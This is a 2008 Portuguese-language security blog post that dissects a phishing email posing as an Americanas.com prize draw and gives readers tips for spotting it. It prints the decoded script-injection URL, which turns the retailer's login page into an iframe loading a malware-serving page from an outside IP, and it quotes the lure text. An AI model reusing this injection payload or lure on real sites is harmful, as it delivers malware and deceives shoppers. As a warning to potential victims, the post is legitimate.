---
title: "AMERICANAS.COM – Voce foi sorteado!"
slug: "americanascom-voce-foi-sorteado"
date: 2008-04-17T15:15:08-03:00
lastmod: 2013-11-26T21:20:17-03:00
description: "Scam da Americanas.com simula um sorteio de TV LCD e usa JavaScript para levar o usuário ao site malicioso, além de java para instalar malware em seu computador."
categories: ["sec"]
tags: ["Americanas.com", "prêmio", "scam", "Sorteio"]
wpId: 1496
comments: false
---

Entre os vários tipos de **Phishing Scam** que existem, os que dão mais resultado são os que oferecem algum prêmio. O fato de oferecer algo caro e que seja um sonho de consumo da pessoa, um carro, celular, computador, TV de Plasma, o que seja, faz com que o destinatário fique cego e não perceba os truques presentes.

Esse Scam é até muito bem feito, pois usa uma técnica diferente para direcionar o usuário ao endereço malicioso e applet java para instalar malware. Algo chamado Javascript Injection. O link possui uma instrução que invalida todo o restante, então, para os leigos, o link está corretamente direcionado para o site das Lojas Americanas. Outras dicas são:

<ol>
<li>Você alguma vez comprou no site Americanas.com ou Submarino.com? Caso contrário, qualquer e-mail que chegue dizendo-se passar por um desses serviços é MENTIRA. Apague imediatamente.</li>
<li>Não achou estranho você ser &#8220;sorteado&#8221; e nem mesmo o seu nome aparecer no e-mail? E como assim você precisa &#8220;validar seu e-mail&#8221;? Eles sabem quem é você, possuem seu endereço completo e seu telefone. Algum motivo para enviarem um e-mail?</li>
<li>Note o link. Ele veio enorme e com muitos caracteres estranhos, não? Isso é uma tentativa de execução de javascript direto no seu navegador. Recebi 2 e-mails desses, mas só o segundo continha o código correto, o primeiro não fazia absolutamente nada, ou seja, os &#8220;hackers phodões&#8221; fizeram merda e erraram o código. A URL depois de decodificada fica assim:<br />
<blockquote><p>http://carrinho.americanas.com.br/portal/meuCadastro.portal?_nfpb=true&amp; LoginControllerPortlet_actionOverride=&lt;script&gt;window.onload=function(){ with(document.body.style){border=&#8221;none&#8221;;margin=&#8221;0 0 0 0&#8243;};document.body.innerHTML='&lt;iframe src=http://203.124.22.143/java/index.htm style=border:none;height:700;width:1000&gt;&#8217;};document.title=&#8217;Americanas&#8217; &lt;/script&gt;&lt;textarea&gt;</p></blockquote>
</li>
<li>Ao entrar no site que o e-mail tentava direcionar, abre-se uma tela pedindo solicitação para instalar um JAVA. Atenção! Um applet java possui os mesmos direitos de acesso ao seu computador que o usuário que o está executando, em sua maioria, o administrador. Isso é um perigo potencial e instalar essa solicitação é altamente desaconselhada. A tela exibida está abaixo.</li>
</ol>

**Mensagem original (screenshot)**

[<img loading="lazy" decoding="async" src="" title="Flickr: Americanas.com Você foi Sorteado" alt="Flickr: Americanas.com Você foi Sorteado" border="0" height="500" width="381" />](http://flickr.com/photos/manoelnetto/2421020266/ "Flickr: Americanas.com Você foi sorteado")

**Tela que simula o site Americanas.com (screenshot)**

[<img loading="lazy" decoding="async" src="" title="Flickr: Americanas.com Você foi Sorteado" alt="Flickr: Americanas.com Você foi Sorteado" border="0" height="455" width="500" />](http://flickr.com/photos/manoelnetto/2421616150/ "Flickr: Americanas.com Você foi sorteado")

**Mensagem original (texto)**

> Você está entre os 10 e-mails sorteados da Promoção Cliente Especial. TV 42″ LCD (1920 X 1080 Pixels), Full HD, 2 Conexões HDMI e Double Window – 42LY3RF – LG
>
> Seu e-mail foi sorteado entre os milhares em nosso banco de dados e você foi selecionado para ganhar uma [TV LCD](https://garimpamos.com.br/tv-lcd "Shopping - Veja ofertas de TV LCD na TecnoLojinha")! Apenas 10 e-mails foram sorteados, e desses 10, apenas 1 será o ganhador da Promoção Americanas Cliente Especial. Você está na reta final para ter uma TV LCD 42″, basta acessar nosso link clicando no botão Validar Email logo abaixo e confirmar seu nome e endereço
>
> ATENÇÃO: A Americanas.com não solicita dados como cartão de credito por e-mail.
>
> Sempre confira se o link é para o site verdadeiro da Americanas.com
>
> Nunca informe sua senha para terceiros.
>
> Seu e-mail precisa ser verificado por você caso deseje participar da promoção. Para isso basta clicar no botão Validar E-mail.
>
> <p><cite>Mensagem recebida por e-mail em 16/04/2008</cite></p>
